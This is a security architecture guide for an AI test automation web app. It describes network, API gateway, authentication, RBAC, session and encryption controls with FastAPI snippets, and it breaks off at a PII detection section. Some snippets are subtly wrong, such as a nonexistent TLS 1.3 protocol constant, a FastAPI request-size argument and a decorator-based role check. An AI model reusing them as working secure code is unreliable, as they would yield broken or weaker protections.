# Comprehensive Security Architecture - AI Test Automation Suite

## Executive Summary

This document provides a complete security architecture for the AI Test Automation Suite, covering all security layers from network security to application security, data protection, and compliance.

---

## Table of Contents

1. [Security Architecture Overview](#security-architecture-overview)
2. [Layer-by-Layer Security Controls](#layer-by-layer-security-controls)
3. [Authentication & Authorization](#authentication--authorization)
4. [Data Security](#data-security)
5. [Network Security](#network-security)
6. [API Security](#api-security)
7. [Secrets Management](#secrets-management)
8. [Input Validation & Sanitization](#input-validation--sanitization)
9. [Security Monitoring & Logging](#security-monitoring--logging)
10. [Compliance & Privacy](#compliance--privacy)
11. [Threat Model & Mitigations](#threat-model--mitigations)
12. [Security Best Practices](#security-best-practices)

---

## Security Architecture Overview

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                         COMPREHENSIVE SECURITY LAYERS                                    │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 1: Network Security                                                        │  │
│  │  ├── Firewall Rules                                                               │  │
│  │  ├── HTTPS/TLS Encryption                                                         │  │
│  │  ├── Port Restrictions                                                            │  │
│  │  └── DDoS Protection                                                              │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                    ▼                                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 2: API Gateway Security                                                    │  │
│  │  ├── CORS Policy Enforcement                                                      │  │
│  │  ├── Rate Limiting                                                                │  │
│  │  ├── Request Size Limits                                                          │  │
│  │  └── API Key Validation                                                           │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                    ▼                                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 3: Authentication & Authorization                                          │  │
│  │  ├── User Authentication (Optional - for multi-user)                              │  │
│  │  ├── API Key Management                                                           │  │
│  │  ├── Role-Based Access Control (RBAC)                                             │  │
│  │  └── Session Management                                                           │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                    ▼                                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 4: Application Security                                                    │  │
│  │  ├── Input Validation                                                             │  │
│  │  ├── Output Encoding                                                              │  │
│  │  ├── SQL Injection Prevention                                                     │  │
│  │  ├── XSS Prevention                                                               │  │
│  │  ├── CSRF Protection                                                              │  │
│  │  └── Path Traversal Prevention                                                    │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                    ▼                                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 5: Data Security                                                           │  │
│  │  ├── Encryption at Rest                                                           │  │
│  │  ├── Encryption in Transit                                                        │  │
│  │  ├── Sensitive Data Masking                                                       │  │
│  │  ├── PII Detection & Redaction                                                    │  │
│  │  └── Secure File Storage                                                          │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                    ▼                                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 6: Secrets Management                                                      │  │
│  │  ├── Environment Variables                                                        │  │
│  │  ├── Secure Vaults (AWS Secrets Manager, HashiCorp Vault)                        │  │
│  │  ├── API Key Rotation                                                             │  │
│  │  └── No Hardcoded Credentials                                                     │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                    ▼                                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  Layer 7: Monitoring & Audit                                                      │  │
│  │  ├── Security Event Logging                                                       │  │
│  │  ├── Anomaly Detection                                                            │  │
│  │  ├── Audit Trails                                                                 │  │
│  │  └── Intrusion Detection                                                          │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

## Layer-by-Layer Security Controls

### Layer 1: Network Security

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                              NETWORK SECURITY LAYER                                      │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  1. HTTPS/TLS Encryption                                                          │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Current State: Development (HTTP)                                         │  │  │
│  │  │  Frontend: http://localhost:3005                                           │  │  │
│  │  │  Backend: http://localhost:8005                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  Production Recommendation:                                                │  │  │
│  │  │  Frontend: https://app.example.com                                         │  │  │
│  │  │  Backend: https://api.example.com                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Implementation:                                                           │  │  │
│  │  │  ├── Use Let's Encrypt for free SSL certificates                          │  │  │
│  │  │  ├── TLS 1.3 minimum version                                              │  │  │
│  │  │  ├── Strong cipher suites only                                            │  │  │
│  │  │  ├── HSTS (HTTP Strict Transport Security) headers                        │  │  │
│  │  │  └── Certificate pinning for mobile apps                                  │  │  │
│  │  │                                                                             │  │  │
│  │  │  FastAPI SSL Configuration:                                                │  │  │
│  │  │  uvicorn.run(                                                              │  │  │
│  │  │      app,                                                                  │  │  │
│  │  │      host="0.0.0.0",                                                       │  │  │
│  │  │      port=8005,                                                            │  │  │
│  │  │      ssl_keyfile="/path/to/key.pem",                                      │  │  │
│  │  │      ssl_certfile="/path/to/cert.pem",                                    │  │  │
│  │  │      ssl_version=ssl.PROTOCOL_TLSv1_3                                     │  │  │
│  │  │  )                                                                         │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  2. Firewall Rules                                                                │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Port Restrictions:                                                        │  │  │
│  │  │                                                                             │  │  │
│  │  │  Inbound Rules:                                                            │  │  │
│  │  │  ├── Port 443 (HTTPS) - ALLOW from anywhere                               │  │  │
│  │  │  ├── Port 80 (HTTP) - REDIRECT to 443                                     │  │  │
│  │  │  ├── Port 3005 (Frontend Dev) - ALLOW from localhost only                 │  │  │
│  │  │  ├── Port 8005 (Backend API) - ALLOW from localhost/VPC only              │  │  │
│  │  │  ├── Port 22 (SSH) - ALLOW from specific IPs only                         │  │  │
│  │  │  └── All other ports - DENY                                               │  │  │
│  │  │                                                                             │  │  │
│  │  │  Outbound Rules:                                                           │  │  │
│  │  │  ├── Port 443 (HTTPS) - ALLOW (for API calls to Claude/Gemini)           │  │  │
│  │  │  ├── Port 80 (HTTP) - ALLOW (for package downloads)                       │  │  │
│  │  │  ├── Port 11434 (Ollama) - ALLOW to localhost only                        │  │  │
│  │  │  └── Block all other outbound to prevent data exfiltration                │  │  │
│  │  │                                                                             │  │  │
│  │  │  AWS Security Group Example:                                               │  │  │
│  │  │  {                                                                          │  │  │
│  │  │      "IpProtocol": "tcp",                                                  │  │  │
│  │  │      "FromPort": 8005,                                                     │  │  │
│  │  │      "ToPort": 8005,                                                       │  │  │
│  │  │      "IpRanges": [{"CidrIp": "10.0.0.0/8"}]  // VPC only                  │  │  │
│  │  │  }                                                                          │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  3. DDoS Protection                                                               │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Rate Limiting at Network Level:                                           │  │  │
│  │  │  ├── Max 1000 requests/minute per IP                                       │  │  │
│  │  │  ├── Connection throttling                                                 │  │  │
│  │  │  ├── SYN flood protection                                                  │  │  │
│  │  │  └── IP blocking for repeated violations                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  Cloud DDoS Protection:                                                    │  │  │
│  │  │  ├── AWS Shield (Basic/Advanced)                                           │  │  │
│  │  │  ├── Cloudflare DDoS Protection                                            │  │  │
│  │  │  └── Azure DDoS Protection                                                 │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  4. Network Segmentation                                                         │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  VPC Architecture (Production):                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  ┌─────────────────────────────────────────────────────────┐              │  │  │
│  │  │  │  Public Subnet (DMZ)                                    │              │  │  │
│  │  │  │  ├── Load Balancer (ALB/NLB)                            │              │  │  │
│  │  │  │  ├── NAT Gateway                                         │              │  │  │
│  │  │  │  └── Bastion Host (SSH Jump Server)                     │              │  │  │
│  │  │  └─────────────────────────────────────────────────────────┘              │  │  │
│  │  │                             │                                               │  │  │
│  │  │                             ▼                                               │  │  │
│  │  │  ┌─────────────────────────────────────────────────────────┐              │  │  │
│  │  │  │  Private Subnet (Application)                           │              │  │  │
│  │  │  │  ├── Frontend Server (React)                            │              │  │  │
│  │  │  │  ├── Backend API Server (FastAPI)                       │              │  │  │
│  │  │  │  └── Test Execution Containers                          │              │  │  │
│  │  │  └─────────────────────────────────────────────────────────┘              │  │  │
│  │  │                             │                                               │  │  │
│  │  │                             ▼                                               │  │  │
│  │  │  ┌─────────────────────────────────────────────────────────┐              │  │  │
│  │  │  │  Private Subnet (Data)                                  │              │  │  │
│  │  │  │  ├── Database (RDS/PostgreSQL)                          │              │  │  │
│  │  │  │  ├── File Storage (S3/EFS)                              │              │  │  │
│  │  │  │  └── Secrets Manager                                    │              │  │  │
│  │  │  └─────────────────────────────────────────────────────────┘              │  │  │
│  │  │                                                                             │  │  │
│  │  │  Security:                                                                 │  │  │
│  │  │  ✅ Frontend/Backend cannot directly access internet                       │  │  │
│  │  │  ✅ All internet traffic goes through NAT Gateway                          │  │  │
│  │  │  ✅ Database only accessible from application subnet                       │  │  │
│  │  │  ✅ Each layer has separate security group                                 │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

### Layer 2: API Gateway Security

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                           API GATEWAY SECURITY LAYER                                     │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  1. CORS (Cross-Origin Resource Sharing) Policy                                  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Current Implementation (backend/api_server.py):                           │  │  │
│  │  │                                                                             │  │  │
│  │  │  from fastapi.middleware.cors import CORSMiddleware                        │  │  │
│  │  │                                                                             │  │  │
│  │  │  app.add_middleware(                                                       │  │  │
│  │  │      CORSMiddleware,                                                       │  │  │
│  │  │      allow_origins=[                                                       │  │  │
│  │  │          "http://localhost:3000",                                          │  │  │
│  │  │          "http://localhost:3005",    # Current frontend                    │  │  │
│  │  │          "http://localhost:5173",    # Vite default                        │  │  │
│  │  │          "https://app.example.com"   # Production domain                   │  │  │
│  │  │      ],                                                                     │  │  │
│  │  │      allow_credentials=True,                                               │  │  │
│  │  │      allow_methods=["GET", "POST", "PUT", "DELETE", "OPTIONS"],            │  │  │
│  │  │      allow_headers=[                                                       │  │  │
│  │  │          "Content-Type",                                                   │  │  │
│  │  │          "Authorization",                                                  │  │  │
│  │  │          "X-API-Key",                                                      │  │  │
│  │  │          "X-Request-ID"                                                    │  │  │
│  │  │      ],                                                                     │  │  │
│  │  │      max_age=3600  # Cache preflight requests for 1 hour                  │  │  │
│  │  │  )                                                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Security Benefits:                                                        │  │  │
│  │  │  ✅ Only specified origins can make requests                               │  │  │
│  │  │  ✅ Prevents unauthorized cross-origin requests                            │  │  │
│  │  │  ✅ Configurable per environment (dev/staging/prod)                        │  │  │
│  │  │  ✅ Credentials (cookies) only sent to trusted origins                     │  │  │
│  │  │                                                                             │  │  │
│  │  │  Production Enhancement:                                                   │  │  │
│  │  │  # Read allowed origins from environment variable                          │  │  │
│  │  │  allowed_origins = os.getenv(                                              │  │  │
│  │  │      "ALLOWED_ORIGINS",                                                    │  │  │
│  │  │      "http://localhost:3005"                                               │  │  │
│  │  │  ).split(",")                                                              │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  2. Rate Limiting                                                                 │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Implementation with slowapi:                                              │  │  │
│  │  │                                                                             │  │  │
│  │  │  from slowapi import Limiter, _rate_limit_exceeded_handler                │  │  │
│  │  │  from slowapi.util import get_remote_address                              │  │  │
│  │  │  from slowapi.errors import RateLimitExceeded                             │  │  │
│  │  │                                                                             │  │  │
│  │  │  limiter = Limiter(key_func=get_remote_address)                           │  │  │
│  │  │  app.state.limiter = limiter                                              │  │  │
│  │  │  app.add_exception_handler(RateLimitExceeded, _rate_limit_exceeded_handler)│  │  │
│  │  │                                                                             │  │  │
│  │  │  # Apply rate limits to endpoints                                          │  │  │
│  │  │  @app.post("/api/generate/text")                                           │  │  │
│  │  │  @limiter.limit("10/minute")  # 10 requests per minute                    │  │  │
│  │  │  async def generate_from_text(request: Request, ...):                     │  │  │
│  │  │      ...                                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  @app.post("/api/generate/screenshot")                                     │  │  │
│  │  │  @limiter.limit("5/minute")   # 5 requests per minute (more expensive)   │  │  │
│  │  │  async def generate_from_screenshot(request: Request, ...):               │  │  │
│  │  │      ...                                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  Rate Limit Configuration:                                                │  │  │
│  │  │  ┌────────────────────────────────────────────────────┐                  │  │  │
│  │  │  │ Endpoint                    │ Limit               │                  │  │  │
│  │  │  ├────────────────────────────────────────────────────┤                  │  │  │
│  │  │  │ /api/generate/text          │ 10/minute           │                  │  │  │
│  │  │  │ /api/generate/screenshot    │ 5/minute            │                  │  │  │
│  │  │  │ /api/build-and-run/*        │ 20/minute           │                  │  │  │
│  │  │  │ /api/chat/*                 │ 30/minute           │                  │  │  │
│  │  │  │ /api/files/*                │ 100/minute          │                  │  │  │
│  │  │  │ /api/health                 │ Unlimited           │                  │  │  │
│  │  │  └────────────────────────────────────────────────────┘                  │  │  │
│  │  │                                                                             │  │  │
│  │  │  Security Benefits:                                                        │  │  │
│  │  │  ✅ Prevents API abuse                                                     │  │  │
│  │  │  ✅ Protects against brute force attacks                                   │  │  │
│  │  │  ✅ Reduces AI API costs (prevents excessive AI calls)                     │  │  │
│  │  │  ✅ Fair resource allocation                                               │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  3. Request Size Limits                                                           │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Configuration:                                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  # FastAPI config                                                          │  │  │
│  │  │  app = FastAPI(                                                            │  │  │
│  │  │      title="AI Testing Suite API",                                        │  │  │
│  │  │      max_request_size=50 * 1024 * 1024  # 50MB max request size          │  │  │
│  │  │  )                                                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Uvicorn config                                                          │  │  │
│  │  │  uvicorn.run(                                                              │  │  │
│  │  │      app,                                                                  │  │  │
│  │  │      limit_max_requests=1000,      # Restart worker after 1000 requests  │  │  │
│  │  │      limit_concurrency=100,        # Max 100 concurrent connections      │  │  │
│  │  │      timeout_keep_alive=5          # Keep-alive timeout                   │  │  │
│  │  │  )                                                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Screenshot Upload Limits:                                                 │  │  │
│  │  │  - Max 10 screenshots per request                                          │  │  │
│  │  │  - Max 10MB per screenshot                                                 │  │  │
│  │  │  - Total request size: 50MB                                                │  │  │
│  │  │  - Allowed formats: PNG, JPG, JPEG, GIF, WEBP                              │  │  │
│  │  │                                                                             │  │  │
│  │  │  Security Benefits:                                                        │  │  │
│  │  │  ✅ Prevents memory exhaustion attacks                                     │  │  │
│  │  │  ✅ Protects against zip bomb attacks                                      │  │  │
│  │  │  ✅ Ensures service availability                                           │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  4. API Versioning                                                                │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Current: /api/generate/text                                               │  │  │
│  │  │  Recommended: /api/v1/generate/text                                        │  │  │
│  │  │                                                                             │  │  │
│  │  │  Benefits:                                                                 │  │  │
│  │  │  ✅ Backward compatibility                                                 │  │  │
│  │  │  ✅ Easy API evolution                                                     │  │  │
│  │  │  ✅ Deprecation support                                                    │  │  │
│  │  │                                                                             │  │  │
│  │  │  Example:                                                                  │  │  │
│  │  │  v1_router = APIRouter(prefix="/api/v1")                                  │  │  │
│  │  │  v2_router = APIRouter(prefix="/api/v2")                                  │  │  │
│  │  │                                                                             │  │  │
│  │  │  @v1_router.post("/generate/text")  # Legacy                              │  │  │
│  │  │  @v2_router.post("/generate/text")  # New features                        │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

### Layer 3: Authentication & Authorization

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                      AUTHENTICATION & AUTHORIZATION LAYER                                │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  1. User Authentication (Optional - For Multi-User Setup)                        │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  JWT (JSON Web Token) Based Authentication:                                │  │  │
│  │  │                                                                             │  │  │
│  │  │  from fastapi import Depends, HTTPException, status                        │  │  │
│  │  │  from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials    │  │  │
│  │  │  from jose import JWTError, jwt                                            │  │  │
│  │  │  from datetime import datetime, timedelta                                  │  │  │
│  │  │                                                                             │  │  │
│  │  │  SECRET_KEY = os.getenv("JWT_SECRET_KEY")                                  │  │  │
│  │  │  ALGORITHM = "HS256"                                                       │  │  │
│  │  │  ACCESS_TOKEN_EXPIRE_MINUTES = 30                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  security = HTTPBearer()                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  def create_access_token(data: dict):                                      │  │  │
│  │  │      to_encode = data.copy()                                               │  │  │
│  │  │      expire = datetime.utcnow() + timedelta(minutes=30)                   │  │  │
│  │  │      to_encode.update({"exp": expire})                                     │  │  │
│  │  │      return jwt.encode(to_encode, SECRET_KEY, algorithm=ALGORITHM)        │  │  │
│  │  │                                                                             │  │  │
│  │  │  def verify_token(credentials: HTTPAuthorizationCredentials):             │  │  │
│  │  │      try:                                                                  │  │  │
│  │  │          payload = jwt.decode(                                             │  │  │
│  │  │              credentials.credentials,                                      │  │  │
│  │  │              SECRET_KEY,                                                   │  │  │
│  │  │              algorithms=[ALGORITHM]                                        │  │  │
│  │  │          )                                                                 │  │  │
│  │  │          return payload                                                    │  │  │
│  │  │      except JWTError:                                                      │  │  │
│  │  │          raise HTTPException(                                              │  │  │
│  │  │              status_code=status.HTTP_401_UNAUTHORIZED,                    │  │  │
│  │  │              detail="Invalid authentication credentials"                  │  │  │
│  │  │          )                                                                 │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Protected endpoint example                                              │  │  │
│  │  │  @app.post("/api/generate/text")                                           │  │  │
│  │  │  async def generate_text(                                                  │  │  │
│  │  │      request: TextGenerateRequest,                                         │  │  │
│  │  │      credentials: HTTPAuthorizationCredentials = Depends(security)        │  │  │
│  │  │  ):                                                                         │  │  │
│  │  │      user = verify_token(credentials)                                      │  │  │
│  │  │      # ... rest of endpoint logic                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Login Flow:                                                               │  │  │
│  │  │  1. User submits username/password                                         │  │  │
│  │  │  2. Backend validates credentials                                          │  │  │
│  │  │  3. Backend generates JWT token                                            │  │  │
│  │  │  4. Frontend stores token in localStorage/sessionStorage                   │  │  │
│  │  │  5. Frontend includes token in Authorization header                        │  │  │
│  │  │  6. Backend validates token on each request                                │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  2. API Key Authentication (For Service-to-Service)                              │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Implementation:                                                           │  │  │
│  │  │                                                                             │  │  │
│  │  │  from fastapi import Header, HTTPException                                │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Store API keys in database or vault                                     │  │  │
│  │  │  VALID_API_KEYS = {                                                        │  │  │
│  │  │      "app_key_1": "user@example.com",                                     │  │  │
│  │  │      "app_key_2": "service@example.com"                                   │  │  │
│  │  │  }                                                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  async def verify_api_key(x_api_key: str = Header(...)):                  │  │  │
│  │  │      if x_api_key not in VALID_API_KEYS:                                  │  │  │
│  │  │          raise HTTPException(                                              │  │  │
│  │  │              status_code=403,                                              │  │  │
│  │  │              detail="Invalid API key"                                      │  │  │
│  │  │          )                                                                 │  │  │
│  │  │      return VALID_API_KEYS[x_api_key]                                     │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Protected endpoint                                                      │  │  │
│  │  │  @app.post("/api/generate/text")                                           │  │  │
│  │  │  async def generate_text(                                                  │  │  │
│  │  │      request: TextGenerateRequest,                                         │  │  │
│  │  │      api_user: str = Depends(verify_api_key)                              │  │  │
│  │  │  ):                                                                         │  │  │
│  │  │      # ... endpoint logic                                                  │  │  │
│  │  │                                                                             │  │  │
│  │  │  Security Best Practices:                                                 │  │  │
│  │  │  ✅ API keys should be UUID4 format (32 characters)                        │  │  │
│  │  │  ✅ Store hashed API keys in database                                      │  │  │
│  │  │  ✅ Support key rotation                                                   │  │  │
│  │  │  ✅ Log API key usage                                                      │  │  │
│  │  │  ✅ Set expiration dates for keys                                          │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  3. Role-Based Access Control (RBAC)                                             │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  User Roles:                                                               │  │  │
│  │  │  ┌────────────────────────────────────────────────────────────────┐       │  │  │
│  │  │  │ Role        │ Permissions                                      │       │  │  │
│  │  │  ├────────────────────────────────────────────────────────────────┤       │  │  │
│  │  │  │ Admin       │ Full access (CRUD tests, manage users, config)  │       │  │  │
│  │  │  │ Developer   │ Create/run tests, view results                  │       │  │  │
│  │  │  │ Viewer      │ View tests and results only                     │       │  │  │
│  │  │  │ Service     │ API-only access (no UI)                         │       │  │  │
│  │  │  └────────────────────────────────────────────────────────────────┘       │  │  │
│  │  │                                                                             │  │  │
│  │  │  Implementation:                                                           │  │  │
│  │  │                                                                             │  │  │
│  │  │  from enum import Enum                                                     │  │  │
│  │  │  from functools import wraps                                               │  │  │
│  │  │                                                                             │  │  │
│  │  │  class Role(str, Enum):                                                    │  │  │
│  │  │      ADMIN = "admin"                                                       │  │  │
│  │  │      DEVELOPER = "developer"                                               │  │  │
│  │  │      VIEWER = "viewer"                                                     │  │  │
│  │  │      SERVICE = "service"                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  def require_role(allowed_roles: List[Role]):                             │  │  │
│  │  │      def decorator(func):                                                  │  │  │
│  │  │          @wraps(func)                                                      │  │  │
│  │  │          async def wrapper(*args, **kwargs):                               │  │  │
│  │  │              user = kwargs.get('current_user')                             │  │  │
│  │  │              if user.role not in allowed_roles:                            │  │  │
│  │  │                  raise HTTPException(status_code=403, detail="Forbidden") │  │  │
│  │  │              return await func(*args, **kwargs)                            │  │  │
│  │  │          return wrapper                                                    │  │  │
│  │  │      return decorator                                                      │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Usage example                                                           │  │  │
│  │  │  @app.delete("/api/test-cases/{test_name}")                                │  │  │
│  │  │  @require_role([Role.ADMIN, Role.DEVELOPER])                              │  │  │
│  │  │  async def delete_test(test_name: str, current_user: User):               │  │  │
│  │  │      # Only admin and developer can delete tests                           │  │  │
│  │  │      ...                                                                   │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  4. Session Management                                                            │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Security Measures:                                                        │  │  │
│  │  │  ├── Session timeout: 30 minutes of inactivity                             │  │  │
│  │  │  ├── Absolute session timeout: 8 hours                                     │  │  │
│  │  │  ├── Secure session cookies (HttpOnly, Secure, SameSite)                   │  │  │
│  │  │  ├── Session rotation on privilege escalation                              │  │  │
│  │  │  └── Logout invalidates session server-side                                │  │  │
│  │  │                                                                             │  │  │
│  │  │  Cookie Configuration:                                                     │  │  │
│  │  │  response.set_cookie(                                                      │  │  │
│  │  │      key="session_id",                                                     │  │  │
│  │  │      value=session_id,                                                     │  │  │
│  │  │      httponly=True,      # Prevents XSS access                             │  │  │
│  │  │      secure=True,        # HTTPS only                                      │  │  │
│  │  │      samesite="strict",  # CSRF protection                                 │  │  │
│  │  │      max_age=1800        # 30 minutes                                      │  │  │
│  │  │  )                                                                          │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

### Layer 4: Data Security

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                              DATA SECURITY LAYER                                         │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  1. Encryption at Rest                                                            │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  File System Encryption:                                                   │  │  │
│  │  │  ├── Linux: LUKS (dm-crypt)                                                │  │  │
│  │  │  ├── Windows: BitLocker                                                    │  │  │
│  │  │  ├── macOS: FileVault                                                      │  │  │
│  │  │  └── Cloud: AWS EBS encryption, Azure Disk Encryption                     │  │  │
│  │  │                                                                             │  │  │
│  │  │  Sensitive File Encryption (Python):                                       │  │  │
│  │  │                                                                             │  │  │
│  │  │  from cryptography.fernet import Fernet                                    │  │  │
│  │  │                                                                             │  │  │
│  │  │  class FileEncryption:                                                     │  │  │
│  │  │      def __init__(self):                                                   │  │  │
│  │  │          self.key = os.getenv("ENCRYPTION_KEY").encode()                  │  │  │
│  │  │          self.cipher = Fernet(self.key)                                    │  │  │
│  │  │                                                                             │  │  │
│  │  │      def encrypt_file(self, file_path: str):                               │  │  │
│  │  │          with open(file_path, 'rb') as f:                                  │  │  │
│  │  │              data = f.read()                                               │  │  │
│  │  │          encrypted_data = self.cipher.encrypt(data)                        │  │  │
│  │  │          with open(f"{file_path}.encrypted", 'wb') as f:                   │  │  │
│  │  │              f.write(encrypted_data)                                       │  │  │
│  │  │                                                                             │  │  │
│  │  │      def decrypt_file(self, encrypted_file_path: str):                     │  │  │
│  │  │          with open(encrypted_file_path, 'rb') as f:                        │  │  │
│  │  │              encrypted_data = f.read()                                     │  │  │
│  │  │          return self.cipher.decrypt(encrypted_data)                        │  │  │
│  │  │                                                                             │  │  │
│  │  │  Use Cases:                                                                │  │  │
│  │  │  ✅ Encrypt test input files containing sensitive data                     │  │  │
│  │  │  ✅ Encrypt credentials in .env files                                      │  │  │
│  │  │  ✅ Encrypt screenshots with PII                                           │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  2. Encryption in Transit                                                         │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  HTTPS/TLS Configuration:                                                  │  │  │
│  │  │  ✅ TLS 1.3 (minimum TLS 1.2)                                              │  │  │
│  │  │  ✅ Strong cipher suites:                                                  │  │  │
│  │  │      - TLS_AES_256_GCM_SHA384                                              │  │  │
│  │  │      - TLS_CHACHA20_POLY1305_SHA256                                        │  │  │
│  │  │      - TLS_AES_128_GCM_SHA256                                              │  │  │
│  │  │  ✅ Perfect Forward Secrecy (PFS)                                          │  │  │
│  │  │  ✅ HSTS headers                                                           │  │  │
│  │  │                                                                             │  │  │
│  │  │  External API Calls (to Claude/Gemini):                                    │  │  │
│  │  │  - All API calls use HTTPS                                                 │  │  │
│  │  │  - Certificate verification enabled                                        │  │  │
│  │  │  - No insecure SSL/TLS versions                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Ensure HTTPS for API calls                                              │  │  │
│  │  │  import ssl                                                                │  │  │
│  │  │  import certifi                                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  ssl_context = ssl.create_default_context(cafile=certifi.where())         │  │  │
│  │  │  # anthropic client uses this by default                                   │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  3. PII Detection & Redaction                                                     │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  PIIDetector Implementation (utils/pii_detector.py):                       │  │  │
